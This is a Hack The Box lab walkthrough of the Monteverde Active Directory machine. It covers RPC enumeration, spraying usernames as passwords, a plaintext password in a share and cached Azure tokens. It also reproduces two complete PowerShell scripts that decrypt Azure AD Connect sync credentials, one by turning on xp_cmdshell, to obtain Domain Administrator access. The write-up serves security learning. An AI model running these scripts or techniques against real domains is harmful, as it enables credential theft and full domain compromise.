---
title: "Monteverde HackTheBox Writeup: Azure AD Connect Credential Extraction"
description: >-
  A Hack The Box Windows Active Directory walkthrough covering RPC enumeration,
  password reuse, SMB discovery, WinRM access, and Azure AD Connect credential
  extraction.
icon: microsoft
---

# Monteverde HackTheBox Writeup: Azure AD Connect Credential Extraction

{% embed url="https://app.hackthebox.com/machines/monteverde" %}

{% hint style="warning" %}
**Skills**

* Active Directory enumeration
* SMB and WinRM access
* Azure AD Connect credential extraction
{% endhint %}

### Reconnaissance

#### Workspace setup

{% code overflow="wrap" %}
```bash
ping -c 1 10.129.228.111

mkdir {nmap,content,scripts,exploit}
settarget 10.129.228.111 Monteverde
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1843).png" alt=""><figcaption></figcaption></figure>

#### Full TCP scan

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn --min-rate 2000 -vvv 10.129.228.111 -oG allPorts
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1844).png" alt=""><figcaption></figcaption></figure>

The scan exposes standard Active Directory services, SMB, LDAP, Kerberos, and WinRM:

> 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49673,49674,49676,49696,49750

#### Service scan

{% code overflow="wrap" %}
```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49673,49674,49676,49696,49750 10.129.228.111 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1845).png" alt=""><figcaption></figcaption></figure>

#### Domain discovery

SMB identifies the Active Directory domain as `megabank.local`.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.111
```
{% endcode %}

Add the domain to `/etc/hosts`:

{% code overflow="wrap" %}
```bash
echo '10.129.228.111 megabank.local' >> /etc/hosts
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1846).png" alt=""><figcaption></figcaption></figure>

### Active Directory enumeration

#### Enumerate domain users with RPC

{% code overflow="wrap" %}
```bash
rpcclient -U '' -N "10.129.228.111" -c 'enumdomusers' | awk -F'[][]' '/user:/ {print $2}' > users.txt
```
{% endcode %}

> Guest\
> AAD\_987d7f2f57d2\
> mhope\
> SABatchJobs\
> svc-ata\
> svc-bexec\
> svc-netapp\
> dgalanos\
> roleary\
> smorgan

<figure><img src="../../.gitbook/assets/image (1847).png" alt=""><figcaption></figcaption></figure>

#### Enumerate domain groups with RPC

{% code overflow="wrap" %}
```bash
rpcclient -U '' -N "10.129.228.111" -c 'enumdomgroups' | awk -F'[][]' '/group:/ {print $2}' > groups.txt
```
{% endcode %}

> Enterprise Read-only Domain Controllers\
> Domain Users\
> Domain Guests\
> Domain Computers\
> Group Policy Creator Owners\
> Cloneable Domain Controllers\
> Protected Users\
> DnsUpdateProxy\
> Azure Admins\
> File Server Admins\
> Call Recording Admins\
> Reception\
> Operations\
> Trading\
> HelpDesk\
> Developers

#### LDAP reconnaissance

{% code overflow="wrap" %}
```bash
ldapsearch-ad.py --server "10.129.228.111" --type info
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1849).png" alt=""><figcaption></figcaption></figure>

### Initial access

#### Password reuse

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.111 -u users.txt -p users.txt --continue-on-success
```
{% endcode %}

The following default credential pair is valid:

{% code overflow="wrap" %}
```javascript
[+] MEGABANK.LOCAL\SABatchJobs:SABatchJobs
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1848).png" alt=""><figcaption></figcaption></figure>

#### SMB share review

{% code overflow="wrap" %}
```bash
smbmap -H "10.129.228.111" -u 'SABatchJobs' -p 'SABatchJobs'
```
{% endcode %}

The account has read access to these shares:

> azure\_uploads
>
> IPC$
>
> NETLOGON
>
> SYSVOL
>
> users$

<figure><img src="../../.gitbook/assets/image (1850).png" alt=""><figcaption></figcaption></figure>

The `azure_uploads` share is worth checking:

{% code overflow="wrap" %}
```bash
smbclient --user "SABatchJobs" --password "SABatchJobs" "//10.129.228.111/azure_uploads"
```
{% endcode %}

The share is empty.

<figure><img src="../../.gitbook/assets/image (1851).png" alt=""><figcaption></figcaption></figure>

Next, inspect the `users$` share:

{% code overflow="wrap" %}
```bash
smbclient --user "SABatchJobs" --password "SABatchJobs" "//10.129.228.111/users$"
```
{% endcode %}

It contains folders for four users:

> dgalanos\
> mhope\
> roleary\
> smorgan

<figure><img src="../../.gitbook/assets/image (1852).png" alt=""><figcaption></figcaption></figure>

#### Recover Azure credentials

The `mhope` directory contains an `azure.xml` file with a reusable password:

{% code overflow="wrap" %}
```xml
��<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">
  <Obj RefId="0">
    <TN RefId="0">
      <T>Microsoft.Azure.Commands.ActiveDirectory.PSADPasswordCredential</T>
      <T>System.Object</T>
    </TN>
    <ToString>Microsoft.Azure.Commands.ActiveDirectory.PSADPasswordCredential</ToString>
    <Props>
      <DT N="StartDate">2020-01-03T05:35:00.7562298-08:00</DT>
      <DT N="EndDate">2054-01-03T05:35:00.7562298-08:00</DT>
      <G N="KeyId">00000000-0000-0000-0000-000000000000</G>
      <S N="Password">4n0therD4y@n0th3r$</S>
    </Props>
  </Obj>
</Objs>
```
{% endcode %}

The password is `4n0therD4y@n0th3r$`.

<figure><img src="../../.gitbook/assets/image (1854).png" alt=""><figcaption></figcaption></figure>

Test this password against the enumerated users:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.111 -u users.txt -p '4n0therD4y@n0th3r$' --continue-on-success
```
{% endcode %}

The password belongs to `mhope`.

<figure><img src="../../.gitbook/assets/image (1865).png" alt=""><figcaption></figcaption></figure>

The `mhope` account belongs to `Remote Management Users`, so WinRM access is available.

{% code overflow="wrap" %}
```bash
nxc winrm 10.129.228.111 -u 'mhope' -p '4n0therD4y@n0th3r$'

evil-winrm -i 10.129.228.111 -u 'mhope' -p '4n0therD4y@n0th3r$'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1866).png" alt=""><figcaption></figcaption></figure>

### Privilege escalation

#### Review Azure artifacts

The `mhope` account also belongs to the `Azure Admins` group.

<figure><img src="../../.gitbook/assets/image (1867).png" alt=""><figcaption></figcaption></figure>

The `mhope` profile contains a `.Azure` directory with these session artifacts:

> d----- 1/3/2020 5:35 AM ErrorRecords\
> -a---- 1/3/2020 5:31 AM 34 AzurePSDataCollectionProfile.json\
> -a---- 1/3/2020 5:35 AM 2794 AzureRmContext.json\
> -a---- 1/3/2020 5:31 AM 191 AzureRmContextSettings.json\
> -a---- 1/3/2020 5:36 AM 7896 TokenCache.dat

<figure><img src="../../.gitbook/assets/image (1868).png" alt=""><figcaption></figcaption></figure>

`AzureRmContext.json` exposes the Azure account identity:

{% code overflow="wrap" %}
```bash
john@a67632354763outlook.onmicrosoft.com
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1869).png" alt=""><figcaption></figcaption></figure>

`TokenCache.dat` contains cached Azure authentication material, including refresh, access, and ID tokens.

{% code overflow="wrap" %}
```json
{
  "RefreshToken": "AQABAAAAAACQN9QBRU3jT6bcBQLZNUj7aeQ8R2hfsMQE-DIEEp8rOWPiom2rNwROtUThYh6cCyfB9McL8XdHR94VQSY3KAN-SWuINLqSnI_Lfj-vM1nsCu_Kh51XTceMlWr9mZsNYiX5oCnIBT50bCWIlyeZxmpR7L4sfRp_2iESLU06U0QiHBP7L_HR75crAfpQdJ2oJEn9MWYoxFKIHxXRgAp8fwyKa5yVo5usuanLFGofYzvU6YUGwSFwHskyy_iHdmimggyI7pxp2-C0pSlRp6yZp-4JYyvoeTjxqtXkpMR7VnmJ5qIqJvecNcutXPu-SJDWRvvmW_V2se4V1u1ecuJDe02oAmouL7yp8HrcOBNgn9Jg_f27tHJSbONR-rFWFmeYr-Zi84EJbubYBb7DdzZaoCArbYrgglrAOmz85N9-DMbIJdT7ffteT0hu2rHI6OVDvgckNv-XVhwMF55XtjxxxhpR1EljIq07qCPCqSVoNnoyhDawgyYiNRh0EVr1kf6GEA9bAYNMHgf3VN5WApXbb0VzoxozBKNkNiMybB-uA1d9DLs1eOimxrhoKjsK6cyKTsslGe8qgjcLS0pcRDVvNub1_fKQAXqVB4WZXMo_TDSALh-ctiwVVFNRqTeGsdzcfJe7j3WwzuIiuWfIYydSQKaeRo87qtg6v4dHy4hVBOwm-NPah29sOrSNsyuUydhkNK2QXCwn_hV5-7OCwfSJHG9Dja4r8B_iS0-VvcwzRUT_-2t1eNN8vgRgTlgAdotG330U9SshDgVjg27VHIw-e-57ID7FTEjnVfc4loRNjoNJlSAA",
  "ResourceInResponse": "https://graph.windows.net/",
  "Result": {
    "AccessToken": "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6InBpVmxsb1FEU01LeGgxbTJ5Z3FHU1ZkZ0ZwQSIsImtpZCI6InBpVmxsb1FEU01LeGgxbTJ5Z3FHU1ZkZ0ZwQSJ9.eyJhdWQiOiJodHRwczovL2dyYXBoLndpbmRvd3MubmV0LyIsImlzcyI6Imh0dHBzOi8vc3RzLndpbmRvd3MubmV0LzM3MmVmZWE5LTdiYzQtNGI3Ni04ODM5LTk4NGI0NWVkZmI5OC8iLCJpYXQiOjE1NzgwNTgyNzYsIm5iZiI6MTU3ODA1ODI3NiwiZXhwIjoxNTc4MDYyMTc2LCJhY3IiOiIxIiwiYWlvIjoiNDJWZ1lBZ3NZc3BPYkdtYjU4V3ZsK0d3dzhiYXA4bnhoOWlSOEpVQit4OWQ5L0g2MEFBQSIsImFtciI6WyJwd2QiXSwiYXBwaWQiOiIxOTUwYTI1OC0yMjdiLTRlMzEtYTljZi03MTc0OTU5NDVmYzIiLCJhcHBpZGFjciI6IjAiLCJmYW1pbHlfbmFtZSI6IkNsYXJrIiwiZ2l2ZW5fbmFtZSI6IkpvaG4iLCJpcGFkZHIiOiI0Ni40LjIyMy4xNzMiLCJuYW1lIjoiSm9obiIsIm9pZCI6ImU0ZjU2YmMxLTAyMWYtNDc5NS1iY2EyLWJlZGZjODE5ZTkwYSIsInB1aWQiOiIxMDAzMjAwMDkzOTYzMDJCIiwic2NwIjoiNjJlOTAzOTQtNjlmNS00MjM3LTkxOTAtMDEyMTc3MTQ1ZTEwIiwic3ViIjoiVWFTMGI5ZHJsMmlmYzlvSXZjcUFlbzRoY3c1YWpyV3g3bU5DMklrMkRsayIsInRlbmFudF9yZWdpb25fc2NvcGUiOiJFVSIsInRpZCI6IjM3MmVmZWE5LTdiYzQtNGI3Ni04ODM5LTk4NGI0NWVkZmI5OCIsInVuaXF1ZV9uYW1lIjoiam9obkBhNjc2MzIzNTQ3NjNvdXRsb29rLm9ubWljcm9zb2Z0LmNvbSIsInVwbiI6ImpvaG5AYTY3NjMyMzU0NzYzb3V0bG9vay5vbm1pY3Jvc29mdC5jb20iLCJ1dGkiOiJsM2xBR3NBRVYwcVdQelJ1Vkh4U0FBIiwidmVyIjoiMS4wIn0.czHUwYjleGp2C1c_BMZIZkEHz-12R86qmngaiyTeTW_bM659hqetbQylvf_qCJDuxD8e28H6Oqw5Hn1Hwij7yHK-kOjUeUlXkGyzFhQbDf3CQLvFsZioUiHHiighrVjZfu6Rolv8fxoG3Q8cXS-Ms_Wm6RI-zcaK9Eyu841D51jzvYI60rC9HTummktfVURP2xf3DnskqjJF1dDlSi62gPGXGk0xZordZFiGoYAtv8qiMAiSCioN_sw_xWRJ250nvw90biQ1NkPRpSGf8jNpbYktB0Ti8-sNblaGRJBQqmHxZ-0PkSq31op2CzHN7wwYCJOEoJpOtS-x4j1DGZ19hA",
    "AccessTokenType": "Bearer",
    "ExpiresOn": {
      "DateTime": "/Date(1578062173584)/",
      "OffsetMinutes": 0
    },
    "ExtendedExpiresOn": {
      "DateTime": "/Date(1578062173584)/",
      "OffsetMinutes": 0
    },
    "ExtendedLifeTimeToken": false,
    "IdToken": "eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJhdWQiOiIxOTUwYTI1OC0yMjdiLTRlMzEtYTljZi03MTc0OTU5NDVmYzIiLCJpc3MiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC8zNzJlZmVhOS03YmM0LTRiNzYtODgzOS05ODRiNDVlZGZiOTgvIiwiaWF0IjoxNTc4MDU4Mjc2LCJuYmYiOjE1NzgwNTgyNzYsImV4cCI6MTU3ODA2MjE3NiwiYW1yIjpbInB3ZCJdLCJmYW1pbHlfbmFtZSI6IkNsYXJrIiwiZ2l2ZW5fbmFtZSI6IkpvaG4iLCJpcGFkZHIiOiI0Ni40LjIyMy4xNzMiLCJuYW1lIjoiSm9obiIsIm9pZCI6ImU0ZjU2YmMxLTAyMWYtNDc5NS1iY2EyLWJlZGZjODE5ZTkwYSIsInN1YiI6Inl2V2x2eEFSbE84V0pKN0dUUmFYb0p0MHAwelBiUkRIX0EtcC1FTEtFdDgiLCJ0aWQiOiIzNzJlZmVhOS03YmM0LTRiNzYtODgzOS05ODRiNDVlZGZiOTgiLCJ1bmlxdWVfbmFtZSI6ImpvaG5AYTY3NjMyMzU0NzYzb3V0bG9vay5vbm1pY3Jvc29mdC5jb20iLCJ1cG4iOiJqb2huQGE2NzYzMjM1NDc2M291dGxvb2sub25taWNyb3NvZnQuY29tIiwidmVyIjoiMS4wIn0.",
    "TenantId": "372efea9-7bc4-4b76-8839-984b45edfb98",
    "UserInfo": {
      "DisplayableId": "john@a67632354763outlook.onmicrosoft.com",
      "FamilyName": "Clark",
      "GivenName": "John",
      "IdentityProvider": "https://sts.windows.net/372efea9-7bc4-4b76-8839-984b45edfb98/",
      "PasswordChangeUrl": null,
      "PasswordExpiresOn": null,
      "UniqueId": "e4f56bc1-021f-4795-bca2-bedfc819e90a"
    }
  },
  "UserAssertionHash": null
}
```
{% endcode %}

The `C:` drive shows that Microsoft Azure AD Sync is installed.

<figure><img src="../../.gitbook/assets/image (1872).png" alt=""><figcaption></figcaption></figure>

#### Extract Azure AD Connect credentials

Azure AD Connect stores synchronization credentials in its local database. Use the extractor script to decrypt them:

{% code overflow="wrap" %}
```ps1
$client = new-object System.Data.SqlClient.SqlConnection -ArgumentList "Server=127.0.0.1;Database=ADSync;Integrated Security=True"
$client.Open()
$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT keyset_id, instance_id, entropy FROM mms_server_configuration"
$reader = $cmd.ExecuteReader()
$reader.Read() | Out-Null
$key_id = $reader.GetInt32(0)
$instance_id = $reader.GetGuid(1)
$entropy = $reader.GetGuid(2)
$reader.Close()

$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT private_configuration_xml, encrypted_configuration FROM mms_management_agent WHERE ma_type = 'AD'"
$reader = $cmd.ExecuteReader()
$reader.Read() | Out-Null
$config = $reader.GetString(0)
$crypted = $reader.GetString(1)
$reader.Close()

add-type -path 'C:\Program Files\Microsoft Azure AD Sync\Bin\mcrypt.dll'
$km = New-Object -TypeName Microsoft.DirectoryServices.MetadirectoryServices.Cryptography.KeyManager
$km.LoadKeySet($entropy, $instance_id, $key_id)
$key = $null
$km.GetActiveCredentialKey([ref]$key)
$key2 = $null
$km.GetKey(1, [ref]$key2)
$decrypted = $null
$key2.DecryptBase64ToString($crypted, [ref]$decrypted)
$domain = select-xml -Content $config -XPath "//parameter[@name='forest-login-domain']" | select @{Name = 'Domain'; Expression = {$_.node.InnerXML}}
$username = select-xml -Content $config -XPath "//parameter[@name='forest-login-user']" | select @{Name = 'Username'; Expression = {$_.node.InnerXML}}
$password = select-xml -Content $decrypted -XPath "//attribute" | select @{Name = 'Password'; Expression = {$_.node.InnerXML}}
Write-Host ("Domain: " + $domain.Domain)
Write-Host ("Username: " + $username.Username)
Write-Host ("Password: " + $password.Password)
```
{% endcode %}

Run the script:

{% code overflow="wrap" %}
```bash
.\dump.ps1
```
{% endcode %}

The script returns Domain Administrator credentials:

* Administrator
* d0m@in4dminyeah!

<figure><img src="../../.gitbook/assets/image (1873).png" alt=""><figcaption></figcaption></figure>

#### Alternative extraction method

This alternative supports the newer Azure AD Sync cryptographic key storage method.

{% code overflow="wrap" %}
```ps1
Write-Host "AD Connect Sync Credential Extract v2 (@_xpn_)"
Write-Host "`t[ Updated to support new cryptokey storage method ]`n"

$client = new-object System.Data.SqlClient.SqlConnection -ArgumentList "Data Source=(localdb)\.\ADSync2019;Initial Catalog=ADSync"

try {
    $client.Open()
} catch {
    Write-Host "[!] Could not connect to localdb..."
    return
}

Write-Host "[*] Querying ADSync localdb (mms_server_configuration)"

$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT keyset_id, instance_id, entropy FROM mms_server_configuration"
$reader = $cmd.ExecuteReader()
if ($reader.Read() -ne $true) {
    Write-Host "[!] Error querying mms_server_configuration"
    return
}

$key_id = $reader.GetInt32(0)
$instance_id = $reader.GetGuid(1)
$entropy = $reader.GetGuid(2)
$reader.Close()

Write-Host "[*] Querying ADSync localdb (mms_management_agent)"

$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT private_configuration_xml, encrypted_configuration FROM mms_management_agent WHERE ma_type = 'AD'"
$reader = $cmd.ExecuteReader()
if ($reader.Read() -ne $true) {
    Write-Host "[!] Error querying mms_management_agent"
    return
}

$config = $reader.GetString(0)
$crypted = $reader.GetString(1)
$reader.Close()

Write-Host "[*] Using xp_cmdshell to run some Powershell as the service user"

$cmd = $client.CreateCommand()
$cmd.CommandText = "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'powershell.exe -c `"add-type -path ''C:\Program Files\Microsoft Azure AD Sync\Bin\mcrypt.dll'';`$km = New-Object -TypeName Microsoft.DirectoryServices.MetadirectoryServices.Cryptography.KeyManager;`$km.LoadKeySet([guid]''$entropy'', [guid]''$instance_id'', $key_id);`$key = `$null;`$km.GetActiveCredentialKey([ref]`$key);`$key2 = `$null;`$km.GetKey(1, [ref]`$key2);`$decrypted = `$null;`$key2.DecryptBase64ToString(''$crypted'', [ref]`$decrypted);Write-Host `$decrypted`"'"
$reader = $cmd.ExecuteReader()

$decrypted = [string]::Empty

while ($reader.Read() -eq $true -and $reader.IsDBNull(0) -eq $false) {
    $decrypted += $reader.GetString(0)
}

if ($decrypted -eq [string]::Empty) {
    Write-Host "[!] Error using xp_cmdshell to launch our decryption powershell"
    return
}

$domain = select-xml -Content $config -XPath "//parameter[@name='forest-login-domain']" | select @{Name = 'Domain'; Expression = {$_.node.InnerText}}
$username = select-xml -Content $config -XPath "//parameter[@name='forest-login-user']" | select @{Name = 'Username'; Expression = {$_.node.InnerText}}
$password = select-xml -Content $decrypted -XPath "//attribute" | select @{Name = 'Password'; Expression = {$_.node.InnerText}}

Write-Host "[*] Credentials incoming...`n"

Write-Host "Domain: $($domain.Domain)"
Write-Host "Username: $($username.Username)"
Write-Host "Password: $($password.Password)"
```
{% endcode %}

#### Administrator access

Use the recovered credentials to open a WinRM session as `Administrator`:

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.228.111 -u 'Administrator' -p 'd0m@in4dminyeah!'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1882).png" alt=""><figcaption></figcaption></figure>
